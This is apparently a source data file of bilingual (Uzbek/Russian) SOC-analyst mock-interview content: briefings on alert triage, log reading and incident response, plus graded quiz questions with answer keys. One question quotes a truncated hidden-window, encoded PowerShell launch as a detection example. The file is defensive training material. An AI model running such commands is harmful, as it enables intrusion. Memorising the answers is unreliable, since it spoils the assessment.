/**
 * Mock interviews: role-based, three rounds each (concepts, a case scenario,
 * a Python task run in the learner's browser). Answers stay on the server;
 * lib/interview.js runs the adaptive interview and grades it.
 *
 * Adaptive fields:
 * - concept `level`: 1 = definition/recall, 2 = applied, 3 = tricky judgement.
 *   The interviewer starts at 2 and moves up/down after each answer, so every
 *   role needs 3+ per level and at least FORMAT[0].pick - 1 at level 3 (a
 *   flawless run climbs 2, 3, 3, 3, 3, 3).
 * - concept `probe`: the "why?" follow-up asked after a RIGHT answer. It tests
 *   the reasoning behind the answer, so a lucky guess shows up.
 * - scenario step `evidence`: markdown revealed with that step (new log lines,
 *   an alert, a message), or null.
 * - scenario step `consequence`: what the PREVIOUS step's wrong choice led to;
 *   shown only when that step was answered wrong. Step 0 has none.
 *
 * DRAFT text (needs_review): awaiting a native-speaker pass, see CONTENT_REVIEW.md.
 * Each coding task's `expected` values are checked against `reference` by
 * backend/test/interviews.test.js.
 */

/* Skills the scorecard reports on, and the lessons that teach each one. */
const SKILLS = {
  logs:       { uz: 'Loglarni oʻqish', ru: 'Чтение логов', modules: ['logging-and-monitoring', 'siem-and-alerts', 'linux-packages-logs'] },
  ir:         { uz: 'Hodisaga javob', ru: 'Реагирование на инциденты', modules: ['incident-response', 'siem-and-alerts'] },
  networking: { uz: 'Tarmoqlar', ru: 'Сети', modules: ['tcp-and-udp', 'dns-basics', 'what-is-a-firewall'] },
  threats:    { uz: 'Hujum turlari', ru: 'Типы атак', modules: ['common-attacks', 'malware-basics', 'threats-and-risks'] },
  phishing:   { uz: 'Fishing tahlili', ru: 'Анализ фишинга', modules: ['social-engineering-tactics', 'links-and-attachments', 'read-the-message'] },
  recon:      { uz: 'Razvedka va skanerlash', ru: 'Разведка и сканирование', modules: ['reconnaissance', 'scanning-and-enumeration'] },
  exploit:    { uz: 'Ekspluatatsiya', ru: 'Эксплуатация', modules: ['exploitation-basics', 'privilege-escalation-and-lateral-movement'] },
  web:        { uz: 'Veb zaifliklar', ru: 'Веб-уязвимости', modules: ['what-is-sql-injection', 'xss-basics', 'broken-access-control', 'csrf'] },
  reporting:  { uz: 'Etika va hisobot', ru: 'Этика и отчёт', modules: ['ethics-and-authorization', 'reporting-and-remediation'] },
  crypto:     { uz: 'Kriptografiya', ru: 'Криптография', modules: ['hashing-vs-encryption', 'password-hashing', 'tls-certificates'] },
  auth:       { uz: 'Autentifikatsiya', ru: 'Аутентификация', modules: ['authentication-and-sessions', 'passwords-and-mfa'] },
  cloud:      { uz: 'Bulut xavfsizligi', ru: 'Облачная безопасность', modules: ['shared-responsibility', 'cloud-identity-and-access', 'cloud-storage-security'] },
  hardening:  { uz: 'Himoyani kuchaytirish', ru: 'Укрепление защиты', modules: ['security-headers', 'hardening-and-patching', 'vulnerability-management'] },
  python:     { uz: 'Python skriptlar', ru: 'Python-скрипты', modules: ['python-security-scripting', 'python-data-structures'] },
};

/* ── SOC analyst ────────────────────────────────────────────────────────── */
const SOC = {
  slug: 'soc-analyst',
  icon: 'shield-check',
  level: 'junior',
  needs_review: true,
  title: { uz: 'SOC tahlilchisi (L1)', ru: 'Аналитик SOC (L1)' },
  summary: {
    uz: 'Ogohlantirishlarni saralash, loglardan hujumni topish va hodisani toʻgʻri eskalatsiya qilish.',
    ru: 'Сортировка алертов, поиск атаки в логах и правильная эскалация инцидента.',
  },
  skills: ['logs', 'ir', 'networking', 'threats', 'phishing', 'python'],
  brief: [
    {
      title: { uz: 'Ogohlantirishni saralash (triage)', ru: 'Сортировка алертов (триаж)' },
      body: {
        uz: `SOC tahlilchisining asosiy ishi - har bir ogohlantirishga tez va asosli javob berish. Har bir alert uchun uchta savolga javob toping:

1. **Bu haqiqiy hujummi?** *True positive* - haqiqiy tahdid; *false positive* - qoida notoʻgʻri ishlagan; *benign true positive* - qoida toʻgʻri ishlagan, lekin harakat ruxsat etilgan (masalan, administrator skaneri).
2. **Qanchalik jiddiy?** Jiddiylik = taʼsir × ehtimollik. Muvaffaqiyatli kirish, imtiyozli hisob yoki koʻp xostga tarqalish - yuqori darajadagi belgilar.
3. **Kimga uzataman?** L1 tahlilchi hodisani yopmaydi - u dalillarni yigʻadi, playbook boʻyicha birinchi choralarni koʻradi va L2 ga *aniq xulosa* bilan uzatadi.

> Yaxshi eskalatsiya: "203.0.113.45 dan 'admin' ga 480 ta muvaffaqiyatsiz urinish, 02:14 da muvaffaqiyatli kirish, soʻng yangi foydalanuvchi yaratildi. Xost tarmoqdan ajratildi."

Kontekstni doim tekshiring: bu IP ilgari koʻringanmi, foydalanuvchi odatda qayerdan kiradi, xost qanchalik muhim.`,
        ru: `Главная работа аналитика SOC - быстро и обоснованно реагировать на каждый алерт. Для каждого алерта ответьте на три вопроса:

1. **Это реальная атака?** *True positive* - реальная угроза; *false positive* - правило сработало ошибочно; *benign true positive* - правило сработало верно, но действие разрешено (например, сканер администратора).
2. **Насколько серьёзно?** Серьёзность = воздействие × вероятность. Успешный вход, привилегированная учётная запись или распространение на несколько хостов - признаки высокого уровня.
3. **Кому передать?** Аналитик L1 не закрывает инцидент сам - он собирает доказательства, выполняет первые шаги плейбука и передаёт L2 с *чётким выводом*.

> Хорошая эскалация: «480 неудачных попыток на 'admin' с 203.0.113.45, успешный вход в 02:14, затем создан новый пользователь. Хост изолирован от сети».

Всегда проверяйте контекст: видели ли этот IP раньше, откуда обычно входит пользователь, насколько важен хост.`,
      },
    },
    {
      title: { uz: 'Loglarni oʻqish', ru: 'Чтение логов' },
      body: {
        uz: `Log - bu "kim, nima, qachon, qayerdan" savollariga javob. Eng koʻp uchraydigan manbalar:

| Manba | Nimani koʻrsatadi | Muhim maydonlar |
|---|---|---|
| Linux \`/var/log/auth.log\` | SSH va sudo | \`Failed password\`, \`Accepted\`, IP, foydalanuvchi |
| Windows Security | Kirishlar | 4624 (muvaffaqiyatli), 4625 (muvaffaqiyatsiz), 4720 (yangi hisob) |
| Veb-server access log | HTTP soʻrovlar | IP, metod, yoʻl, status kodi, User-Agent |
| DNS / proxy | Tashqi aloqalar | Domen, vaqt, hajm |

**Vaqt chizigʻi (timeline)** tuzing: hodisalarni vaqt boʻyicha tartiblang va har bir qadamni bitta qatorda yozing. Barcha tizimlarda vaqt **NTP** orqali sinxron boʻlishi shart - aks holda turli loglarni solishtirib boʻlmaydi.

Belgilarga eʼtibor bering: qisqa vaqtda koʻp \`4625\`, kechasi gʻayrioddiy mamlakatdan kirish, bir xil oraliqda takrorlanuvchi DNS soʻrovlari (*beaconing*).`,
        ru: `Лог отвечает на вопросы «кто, что, когда, откуда». Самые частые источники:

| Источник | Что показывает | Важные поля |
|---|---|---|
| Linux \`/var/log/auth.log\` | SSH и sudo | \`Failed password\`, \`Accepted\`, IP, пользователь |
| Windows Security | Входы | 4624 (успешный), 4625 (неудачный), 4720 (новая учётка) |
| Access-лог веб-сервера | HTTP-запросы | IP, метод, путь, код ответа, User-Agent |
| DNS / прокси | Внешние соединения | Домен, время, объём |

Стройте **таймлайн**: упорядочьте события по времени и опишите каждый шаг одной строкой. Время на всех системах должно быть синхронизировано через **NTP** - иначе логи разных систем не сопоставить.

Обращайте внимание на признаки: много \`4625\` за короткое время, ночной вход из необычной страны, DNS-запросы через равные интервалы (*beaconing*).`,
      },
    },
    {
      title: { uz: 'Hodisaga javob berish bosqichlari', ru: 'Этапы реагирования на инцидент' },
      body: {
        uz: `NIST SP 800-61 boʻyicha hodisaga javob toʻrt bosqichdan iborat:

1. **Tayyorgarlik** - playbooklar, kontaktlar roʻyxati, log yigʻish oldindan sozlangan.
2. **Aniqlash va tahlil** - alertni tasdiqlash, koʻlamini aniqlash, dalillarni saqlash.
3. **Cheklash, yoʻq qilish, tiklash** - avval tarqalishni toʻxtatish (xostni ajratish, hisobni bloklash), soʻng sababni yoʻq qilish (zararli fayl, backdoor), keyin xizmatni xavfsiz qayta tiklash.
4. **Hodisadan keyingi tahlil** - nima ishladi, nima ishlamadi, qaysi qoida yoki jarayon oʻzgaradi.

Ikki muhim qoida: **dalilni buzmang** (xostni oʻchirib qoʻyish xotiradagi izlarni yoʻqotadi - tarmoqdan ajratish yaxshiroq) va **har bir harakatni vaqti bilan yozib boring**.`,
        ru: `По NIST SP 800-61 реагирование состоит из четырёх этапов:

1. **Подготовка** - плейбуки, список контактов, сбор логов настроен заранее.
2. **Обнаружение и анализ** - подтвердить алерт, определить масштаб, сохранить доказательства.
3. **Сдерживание, устранение, восстановление** - сначала остановить распространение (изолировать хост, заблокировать учётку), затем устранить причину (вредоносный файл, бэкдор), потом безопасно восстановить сервис.
4. **Разбор после инцидента** - что сработало, что нет, какое правило или процесс меняем.

Два важных правила: **не уничтожайте доказательства** (выключение хоста стирает следы в памяти - лучше изолировать его от сети) и **записывайте каждое действие со временем**.`,
      },
    },
    {
      title: { uz: 'SOC da koʻrinadigan hujumlar', ru: 'Атаки, которые видит SOC' },
      body: {
        uz: `- **Brute force** - bitta hisobga koʻp parol. Belgisi: bitta IP, bitta foydalanuvchi, koʻp xato.
- **Password spraying** - koʻp hisobga bitta-ikkita keng tarqalgan parol. Belgisi: bitta IP, *koʻp* foydalanuvchi, har biriga kam urinish - shuning uchun bloklash qoidalariga tushmaydi.
- **Fishing** - soxta domen (\`paypa1.com\`), SPF/DKIM xatosi, ikki kengaytmali ilova (\`invoice.pdf.exe\`).
- **Beaconing** - zararli dastur boshqaruv serveriga muntazam oraliqda murojaat qiladi.
- **Lateral movement** - bitta hisob qisqa vaqtda koʻp xostga kiradi (RDP 3389, SMB 445).

Har bir hujum uchun **IOC** (Indicator of Compromise) yigʻing: IP, domen, fayl xeshi, URL. Ular boshqa xostlarni tekshirish va bloklash uchun kerak.`,
        ru: `- **Brute force** - много паролей к одной учётке. Признак: один IP, один пользователь, много ошибок.
- **Password spraying** - один-два популярных пароля ко многим учёткам. Признак: один IP, *много* пользователей, мало попыток на каждого - поэтому правила блокировки не срабатывают.
- **Фишинг** - поддельный домен (\`paypa1.com\`), ошибка SPF/DKIM, вложение с двойным расширением (\`invoice.pdf.exe\`).
- **Beaconing** - вредонос обращается к управляющему серверу через равные интервалы.
- **Lateral movement** - одна учётка за короткое время входит на много хостов (RDP 3389, SMB 445).

Для каждой атаки собирайте **IOC** (индикаторы компрометации): IP, домен, хеш файла, URL. Они нужны, чтобы проверить и заблокировать другие хосты.`,
      },
    },
  ],
  concepts: [
    { id: 'soc-c1', skill: 'logs', level: 1, answer: 1,
      q: { uz: 'Windows Security logida 4625 hodisasi nimani bildiradi?', ru: 'Что означает событие 4625 в журнале Windows Security?' },
      options: { uz: ['Muvaffaqiyatli kirish', 'Muvaffaqiyatsiz kirish urinishi', 'Yangi hisob yaratildi', 'Tizim qayta yuklandi'], ru: ['Успешный вход', 'Неудачная попытка входа', 'Создана новая учётная запись', 'Перезагрузка системы'] },
      why: { uz: '4625 - muvaffaqiyatsiz kirish. 4624 - muvaffaqiyatli, 4720 - yangi hisob.', ru: '4625 - неудачный вход. 4624 - успешный, 4720 - новая учётная запись.' },
      probe: { answer: 1,
        q: { uz: 'Bitta IP dan qisqa vaqtda yuzlab 4625, soʻng shu IP dan 4624. Bu ketma-ketlik nimani bildiradi?', ru: 'Сотни 4625 с одного IP за короткое время, затем 4624 с того же IP. Что означает такая последовательность?' },
        options: { uz: ['Foydalanuvchi parolini eslab qoldi - xavf yoʻq', 'Parol tanlash muvaffaqiyatli boʻlgan boʻlishi mumkin - hisobni buzilgan deb tekshirish kerak', 'Hisob avtomatik bloklandi', 'Tizim yangilanishdan keyin qayta ishga tushdi'], ru: ['Пользователь вспомнил пароль - риска нет', 'Подбор пароля, вероятно, удался - учётку нужно считать скомпрометированной и проверить', 'Учётка автоматически заблокирована', 'Система перезапустилась после обновления'] },
        why: { uz: 'Koʻp 4625 dan keyingi 4624 - klassik buzilish belgisi: tanlash ishladi. Hisobni darhol tekshiring va cheklang.', ru: '4624 после множества 4625 - классический признак компрометации: подбор сработал. Учётку сразу проверяют и ограничивают.' } } },
    { id: 'soc-c2', skill: 'threats', level: 2, answer: 2,
      q: { uz: 'Password spraying hujumini brute force dan nima ajratadi?', ru: 'Чем password spraying отличается от brute force?' },
      options: { uz: ['Faqat SSH ga qilinadi', 'Parol xeshlarini oflayn buzadi', 'Bitta keng tarqalgan parolni koʻp hisoblarga sinaydi', 'Faqat ichki tarmoqdan boʻladi'], ru: ['Проводится только по SSH', 'Взламывает хеши паролей офлайн', 'Пробует один популярный пароль на многих учётках', 'Возможна только из внутренней сети'] },
      why: { uz: 'Spraying har bir hisobga kam urinish qiladi, shuning uchun bloklash chegarasiga yetmaydi.', ru: 'Spraying делает мало попыток на учётку, поэтому не достигает порога блокировки.' },
      probe: { answer: 0,
        q: { uz: 'Nega spraying odatiy "5 ta xatodan keyin bloklash" qoidasiga tushmaydi va uni qanday aniqlash mumkin?', ru: 'Почему spraying не попадает под правило «блокировка после 5 ошибок» и как его поймать?' },
        options: { uz: ['Har bir hisobga chegaradan kam urinish qiladi; bitta manbadan koʻp turli hisoblarga xatolarni sanaydigan qoida kerak', 'U shifrlangan trafikdan foydalanadi; faqat TLS ni ochib aniqlanadi', 'U faqat kechasi boʻladi; tungi kirishlarni taqiqlash kerak', 'Parollar toʻgʻri boʻlgani uchun uni aniqlab boʻlmaydi'], ru: ['На каждую учётку меньше попыток, чем порог; нужно правило, которое считает ошибки по многим разным учёткам из одного источника', 'Он использует шифрованный трафик; ловится только расшифровкой TLS', 'Он бывает только ночью; надо запретить ночные входы', 'Пароли правильные, поэтому поймать нельзя'] },
        why: { uz: 'Hisob boʻyicha emas, manba boʻyicha sanash kerak: bitta IP dan 50 ta turli hisobga 1-2 tadan xato - spraying belgisi.', ru: 'Считать надо не по учётке, а по источнику: 1-2 ошибки на 50 разных учёток с одного IP - признак spraying.' } } },
    { id: 'soc-c3', skill: 'ir', level: 1, answer: 0,
      q: { uz: '"False positive" nima?', ru: 'Что такое «false positive»?' },
      options: { uz: ['Qoida ishladi, lekin haqiqiy tahdid yoʻq', 'Hujum boʻldi, lekin qoida ishlamadi', 'Tasdiqlangan hujum', 'Takroriy alert'], ru: ['Правило сработало, но реальной угрозы нет', 'Атака была, но правило не сработало', 'Подтверждённая атака', 'Повторный алерт'] },
      why: { uz: 'Hujum boʻlib, qoida ishlamasa - bu false negative, u ancha xavfliroq.', ru: 'Если атака была, а правило молчало - это false negative, он гораздо опаснее.' },
      probe: { answer: 3,
        q: { uz: 'Bitta qoida kuniga 400 ta false positive beradi. Eng toʻgʻri yechim?', ru: 'Одно правило даёт 400 false positive в день. Самое верное решение?' },
        options: { uz: ['Qoidani butunlay oʻchirish - shovqin yoʻqoladi', 'Bu alertlarni avtomatik yopadigan skript yozish', 'Hech narsa qilmaslik - koʻp alert yaxshi', 'Qoidani sozlash (tuning): maʼlum xavfsiz manbalarni istisno qilish, chegarani oʻzgartirish - shunda haqiqiy hujum sezilmay qolmaydi'], ru: ['Полностью отключить правило - шум исчезнет', 'Написать скрипт, который автоматически закрывает эти алерты', 'Ничего не делать - много алертов это хорошо', 'Настроить правило (тюнинг): исключить известные безопасные источники, сменить порог - чтобы реальная атака не прошла незамеченной'] },
        why: { uz: 'Oʻchirish yoki avto-yopish false positive ni false negative ga almashtiradi - bu yomonroq. Shovqin sozlash bilan kamaytiriladi.', ru: 'Отключение или автозакрытие меняет false positive на false negative - это хуже. Шум снижают тюнингом.' } } },
    { id: 'soc-c4', skill: 'ir', level: 2, answer: 3,
      q: { uz: 'Xodimning kompyuterida ransomware xabari paydo boʻldi. Birinchi toʻgʻri qadam?', ru: 'На компьютере сотрудника появилась записка вымогателя. Верный первый шаг?' },
      options: { uz: ['Kompyuterni darhol oʻchirish', 'Toʻlov haqida xabar yozish', 'Fayllarni boshqa diskka koʻchirish', 'Xostni tarmoqdan ajratib, eskalatsiya qilish'], ru: ['Сразу выключить компьютер', 'Написать вымогателям', 'Скопировать файлы на другой диск', 'Изолировать хост от сети и эскалировать'] },
      why: { uz: 'Ajratish tarqalishni toʻxtatadi va xotiradagi dalillarni saqlaydi; oʻchirish ularni yoʻqotadi.', ru: 'Изоляция останавливает распространение и сохраняет следы в памяти; выключение их стирает.' },
      probe: { answer: 2,
        q: { uz: 'Nega kompyuterni oʻchirish emas, aynan tarmoqdan ajratish kerak?', ru: 'Почему компьютер нужно именно изолировать от сети, а не выключить?' },
        options: { uz: ['Oʻchirish qimmatroq turadi', 'Ajratilgan kompyuter oʻzini oʻzi tiklaydi', 'Ajratish tarqalishni toʻxtatadi va xotiradagi izlarni (jarayonlar, ulanishlar, baʼzan kalitlar) saqlaydi; oʻchirish ularni yoʻqotadi', 'Farqi yoʻq, ikkalasi bir xil'], ru: ['Выключение обходится дороже', 'Изолированный компьютер сам восстановится', 'Изоляция останавливает распространение и сохраняет следы в памяти (процессы, соединения, иногда ключи); выключение их стирает', 'Разницы нет'] },
        why: { uz: 'Operativ xotira - eng qimmatli dalil: undagi jarayon va tarmoq ulanishlari quvvat oʻchishi bilan yoʻqoladi.', ru: 'Оперативная память - ценнейшая улика: процессы и сетевые соединения исчезают при отключении питания.' } } },
    { id: 'soc-c5', skill: 'networking', level: 2, answer: 1,
      q: { uz: 'Qaysi belgi beaconing ga koʻproq mos keladi?', ru: 'Какой признак больше всего похож на beaconing?' },
      options: { uz: ['Bitta katta fayl yuklab olindi', 'Har 60 soniyada nodir domenga DNS soʻrovi', 'Ish vaqtida koʻp veb-sahifalar ochildi', 'Printerga koʻp soʻrov'], ru: ['Скачан один большой файл', 'DNS-запрос к редкому домену каждые 60 секунд', 'Много веб-страниц в рабочее время', 'Много запросов к принтеру'] },
      why: { uz: 'Zararli dastur boshqaruv serveriga muntazam, mashinaviy oraliqda murojaat qiladi.', ru: 'Вредонос обращается к управляющему серверу через регулярные, «машинные» интервалы.' },
      probe: { answer: 0,
        q: { uz: 'Muntazam oraliq nega muhim belgi, axir brauzerlar ham koʻp soʻrov yuboradi?', ru: 'Почему регулярный интервал - важный признак, ведь браузеры тоже шлют много запросов?' },
        options: { uz: ['Odam va oddiy dasturlar notekis ishlaydi; har 60 soniyada aniq takrorlanish - mashina avtomatikasi, masalan C2 ga murojaat', 'Muntazam soʻrovlar har doim zararli', 'Brauzerlar DNS dan foydalanmaydi', 'Oraliq ahamiyatsiz, faqat hajm muhim'], ru: ['Люди и обычные программы работают неравномерно; точный повтор каждые 60 секунд - машинная автоматика, например обращение к C2', 'Регулярные запросы всегда вредоносны', 'Браузеры не используют DNS', 'Интервал неважен, важен только объём'] },
        why: { uz: 'Lekin ehtiyot boʻling: yangilanish xizmatlari ham muntazam murojaat qiladi. Shuning uchun domen obroʻsi va nodirligini ham tekshiring.', ru: 'Но осторожно: службы обновлений тоже обращаются регулярно. Поэтому проверяйте и репутацию, и редкость домена.' } } },
    { id: 'soc-c6', skill: 'logs', level: 1, answer: 2,
      q: { uz: 'SIEM ning asosiy vazifasi nima?', ru: 'Какова главная задача SIEM?' },
      options: { uz: ['Zararli fayllarni oʻchirish', 'Parollarni saqlash', 'Loglarni bir joyga yigʻish va ularni bogʻlab tahlil qilish', 'Trafikni shifrlash'], ru: ['Удалять вредоносные файлы', 'Хранить пароли', 'Собирать логи в одном месте и коррелировать их', 'Шифровать трафик'] },
      why: { uz: 'SIEM turli manbalarni birlashtiradi va korrelyatsiya qoidalari bilan alert hosil qiladi.', ru: 'SIEM объединяет источники и создаёт алерты по правилам корреляции.' },
      probe: { answer: 1,
        q: { uz: 'Qaysi holat bitta log manbasida emas, faqat SIEM korrelyatsiyasida koʻrinadi?', ru: 'Какая ситуация видна не в одном источнике логов, а только при корреляции в SIEM?' },
        options: { uz: ['Bitta serverda disk toʻldi', 'VPN orqali kirish va 2 daqiqadan soʻng boshqa mamlakatdan shu hisob bilan pochtaga kirish (imkonsiz sayohat)', 'Bitta 4625 hodisasi', 'Antivirus bazasi yangilandi'], ru: ['На одном сервере заполнился диск', 'Вход через VPN, а через 2 минуты вход в почту той же учёткой из другой страны (невозможное перемещение)', 'Одно событие 4625', 'Обновилась база антивируса'] },
        why: { uz: 'Ikki xil tizim (VPN va pochta) loglari bogʻlanganda paydo boʻladigan xulosa - korrelyatsiyaning mohiyati.', ru: 'Вывод, который появляется только при связке логов двух разных систем (VPN и почта), - суть корреляции.' } } },
    { id: 'soc-c7', skill: 'networking', level: 1, answer: 0,
      q: { uz: 'RDP qaysi portda ishlaydi?', ru: 'На каком порту работает RDP?' },
      options: { uz: ['3389', '22', '445', '53'], ru: ['3389', '22', '445', '53'] },
      why: { uz: '3389 - RDP, 22 - SSH, 445 - SMB, 53 - DNS.', ru: '3389 - RDP, 22 - SSH, 445 - SMB, 53 - DNS.' },
      probe: { answer: 2,
        q: { uz: 'Ichki tarmoqda bitta hisob 10 daqiqada 15 ta turli xostga 3389 port orqali ulandi. Bu nimaga oʻxshaydi?', ru: 'Во внутренней сети одна учётка за 10 минут подключилась к 15 разным хостам по порту 3389. На что это похоже?' },
        options: { uz: ['Oddiy ish kuni', 'Printer muammosi', 'Lateral movement - hujumchi buzilgan hisob bilan tarmoq boʻylab harakatlanmoqda', 'DNS xatosi'], ru: ['Обычный рабочий день', 'Проблема с принтером', 'Lateral movement - атакующий перемещается по сети со скомпрометированной учёткой', 'Ошибка DNS'] },
        why: { uz: 'Odam odatda 1-2 ta xostga RDP qiladi. Qisqa vaqtda koʻp xost - tarqalish belgisi, ayniqsa hisob odatda bunday qilmasa.', ru: 'Человек обычно заходит по RDP на 1-2 хоста. Много хостов за короткое время - признак распространения, особенно если учётка обычно так не делает.' } } },
    { id: 'soc-c8', skill: 'threats', level: 1, answer: 3,
      q: { uz: 'Qaysi biri IOC (buzilish belgisi) EMAS?', ru: 'Что из этого НЕ является IOC?' },
      options: { uz: ['Zararli faylning SHA-256 xeshi', 'Boshqaruv serverining IP manzili', 'Fishing domeni', 'Xodimning lavozimi'], ru: ['SHA-256 хеш вредоносного файла', 'IP управляющего сервера', 'Фишинговый домен', 'Должность сотрудника'] },
      why: { uz: 'IOC - texnik belgi, uni boshqa tizimlarda qidirish va bloklash mumkin.', ru: 'IOC - технический признак, который можно искать и блокировать на других системах.' },
      probe: { answer: 1,
        q: { uz: 'Nega faqat fayl xeshlari va IP manzillar roʻyxatiga tayanib boʻlmaydi?', ru: 'Почему нельзя полагаться только на списки хешей файлов и IP-адресов?' },
        options: { uz: ['Ular juda uzun', 'Hujumchi faylning bitta baytini oʻzgartirib yangi xesh, yangi server bilan yangi IP oladi - shuning uchun xatti-harakat belgilari (TTP) ham kerak', 'SIEM xesh va IP larni saqlay olmaydi', 'Ular faqat Linux da ishlaydi'], ru: ['Они слишком длинные', 'Атакующий меняет один байт файла - и хеш новый, берёт новый сервер - и IP новый; поэтому нужны и поведенческие признаки (TTP)', 'SIEM не умеет хранить хеши и IP', 'Они работают только в Linux'] },
        why: { uz: '"Pyramid of Pain": xesh va IP ni almashtirish hujumchi uchun arzon, ish usullarini (TTP) oʻzgartirish esa qimmat.', ru: '«Пирамида боли»: сменить хеш и IP атакующему дёшево, а сменить методы работы (TTP) - дорого.' } } },
    { id: 'soc-c9', skill: 'logs', level: 2, answer: 1,
      q: { uz: 'Nega barcha serverlarda vaqt NTP orqali sinxron boʻlishi kerak?', ru: 'Почему время на всех серверах должно синхронизироваться через NTP?' },
      options: { uz: ['Loglar hajmi kamayadi', 'Turli tizimlar loglarini bitta vaqt chizigʻiga qoʻyish uchun', 'Parollar tezroq tekshiriladi', 'Bu faqat sertifikatlar uchun kerak'], ru: ['Уменьшается объём логов', 'Чтобы сводить логи разных систем в один таймлайн', 'Пароли проверяются быстрее', 'Это нужно только для сертификатов'] },
      why: { uz: 'Bir necha daqiqalik farq ham hodisalar ketma-ketligini buzadi.', ru: 'Даже разница в несколько минут ломает последовательность событий.' },
      probe: { answer: 3,
        q: { uz: 'Veb-server soati 7 daqiqa orqada. Fayrvol logida ulanish 10:02 da, veb-server logida esa shell yuklash 09:56 da. Toʻgʻri xulosa?', ru: 'Часы веб-сервера отстают на 7 минут. В логе фаервола соединение в 10:02, в логе веб-сервера загрузка шелла в 09:56. Верный вывод?' },
        options: { uz: ['Yuklash ulanishdan oldin boʻlgan - demak, bu boshqa hujumchi', 'Loglardan biri soxtalashtirilgan', 'Fayrvol logiga ishonib boʻlmaydi', 'Soat farqini tuzatsak (09:56 + 7 daq = 10:03), yuklash ulanishdan keyin keladi - bu bitta hujum zanjiri'], ru: ['Загрузка была до соединения - значит, это другой атакующий', 'Один из логов подделан', 'Логу фаервола доверять нельзя', 'С поправкой на часы (09:56 + 7 мин = 10:03) загрузка идёт после соединения - это одна цепочка атаки'] },
        why: { uz: 'Sinxronlanmagan soat notoʻgʻri xulosaga olib keladi. NTP boʻlmasa, farqni oʻlchab, har bir manbani tuzatish kerak.', ru: 'Несинхронные часы ведут к ложным выводам. Без NTP нужно измерить сдвиг и поправить каждый источник.' } } },
    { id: 'soc-c10', skill: 'phishing', level: 2, answer: 2,
      q: { uz: 'Xat haqiqatan qaysi serverdan kelganini qayerdan bilish mumkin?', ru: 'Где видно, с какого сервера на самом деле пришло письмо?' },
      options: { uz: ['"From" maydoni', 'Xat mavzusi', '"Received" sarlavhalari va SPF/DKIM natijasi', 'Imzo rasmidagi logotip'], ru: ['Поле «From»', 'Тема письма', 'Заголовки «Received» и результат SPF/DKIM', 'Логотип в подписи'] },
      why: { uz: '"From" ni soxtalashtirish oson; Received zanjiri va SPF/DKIM tekshiruvi esa server tomonidan yoziladi.', ru: '«From» легко подделать; цепочку Received и проверки SPF/DKIM пишут серверы.' },
      probe: { answer: 2,
        q: { uz: 'Xatda `SPF: pass`, joʻnatuvchi esa `security@mybank.example.login-check.example`. Xat xavfsizmi?', ru: 'В письме `SPF: pass`, а отправитель - `security@mybank.example.login-check.example`. Письмо безопасно?' },
        options: { uz: ['Ha, SPF pass - demak xat bankdan', 'Ha, chunki manzilda mybank.example bor', 'Yoʻq: SPF faqat server shu domen nomidan yuborishi mumkinligini tasdiqlaydi; haqiqiy domen - login-check.example, u hujumchiniki boʻlishi mumkin', 'SPF hech narsani tekshirmaydi'], ru: ['Да, SPF pass - значит, письмо от банка', 'Да, ведь в адресе есть mybank.example', 'Нет: SPF подтверждает лишь, что сервер вправе слать от имени домена; настоящий домен - login-check.example, и он может принадлежать атакующему', 'SPF вообще ничего не проверяет'] },
        why: { uz: 'Domen oʻngdan oʻqiladi: oxirgi qismlar - haqiqiy egasi. Hujumchi oʻz domeniga SPF ni oson sozlaydi.', ru: 'Домен читают справа: последние части - настоящий владелец. Атакующий легко настроит SPF на своём домене.' } } },
    { id: 'soc-c11', skill: 'ir', level: 3, answer: 1,
      q: { uz: 'Kecha 03:00 da direktor hisobidan muvaffaqiyatli VPN kirishi bor. Direktor taʼtilda va "men kirmadim" deydi. MFA push tasdiqlangan. Eng ehtimoliy tushuntirish?', ru: 'Вчера в 03:00 успешный вход в VPN под учёткой директора. Директор в отпуске и говорит «я не входил». MFA-push подтверждён. Самое вероятное объяснение?' },
      options: { uz: ['MFA ni buzib boʻlmaydi - demak direktor unutgan', 'MFA charchoq hujumi (push bombing): hujumchi parolni bilgan va koʻp push yuborgan, direktor birini tasodifan tasdiqlagan', 'VPN serveri xato qilgan', 'Soat mintaqasi xatosi'], ru: ['MFA не взломать - значит, директор забыл', 'Атака MFA-усталости (push bombing): атакующий знал пароль и слал много push, директор случайно подтвердил один', 'Ошибка VPN-сервера', 'Ошибка часового пояса'] },
      why: { uz: 'Push-MFA ni qayta-qayta yuborish - maʼlum usul. Himoya: raqam bilan tasdiqlash (number matching) va push sonini cheklash.', ru: 'Массовая рассылка push - известный приём. Защита: подтверждение числом (number matching) и лимит push.' },
      probe: { answer: 2,
        q: { uz: 'Bu hodisada birinchi navbatda nima qilinadi?', ru: 'Что делать в первую очередь?' },
        options: { uz: ['Direktorni ogohlantirib, alertni yopish', 'MFA ni oʻchirib qoʻyish - u baribir yordam bermadi', 'Parolni almashtirish, barcha sessiyalarni bekor qilish va VPN sessiyasi davomida nima qilinganini loglardan tekshirish', 'Butun kompaniya uchun VPN ni oʻchirish'], ru: ['Предупредить директора и закрыть алерт', 'Отключить MFA - он всё равно не помог', 'Сменить пароль, отозвать все сессии и по логам проверить, что делали за время VPN-сессии', 'Отключить VPN всей компании'] },
        why: { uz: 'Parol hujumchida - uni almashtirish va faol sessiyalarni uzish kerak; keyin VPN orqali nimaga kirilganini aniqlang.', ru: 'Пароль у атакующего - его меняют и рвут активные сессии; затем выясняют, куда ходили через VPN.' } } },
    { id: 'soc-c12', skill: 'logs', level: 3, answer: 0,
      q: { uz: '`powershell.exe -nop -w hidden -enc SQBFAFgA...` buyrugʻini `WINWORD.EXE` jarayoni ishga tushirgan. Nega bu jiddiy?', ru: 'Команду `powershell.exe -nop -w hidden -enc SQBFAFgA...` запустил процесс `WINWORD.EXE`. Почему это серьёзно?' },
      options: { uz: ['Word hujjati makros orqali yashirin oynada kodlangan buyruqni ishga tushirgan - fishing ilovasining odatiy zanjiri', 'PowerShell har doim zararli, uni ishlatgan har kim hujumchi', 'Bu Office ning odatiy yangilanishi', 'Faqat -nop parametri xavfli, qolgani normal'], ru: ['Документ Word через макрос запустил закодированную команду в скрытом окне - типичная цепочка фишингового вложения', 'PowerShell всегда вредоносен, любой его запуск - атака', 'Это обычное обновление Office', 'Опасен только параметр -nop, остальное нормально'] },
      why: { uz: 'Ota-jarayon (parent) muhim: Word odatda PowerShell ishga tushirmaydi. `-enc` buyruqni base64 da yashiradi, `-w hidden` oynani yashiradi.', ru: 'Важен родительский процесс: Word обычно не запускает PowerShell. `-enc` прячет команду в base64, `-w hidden` скрывает окно.' },
      probe: { answer: 3,
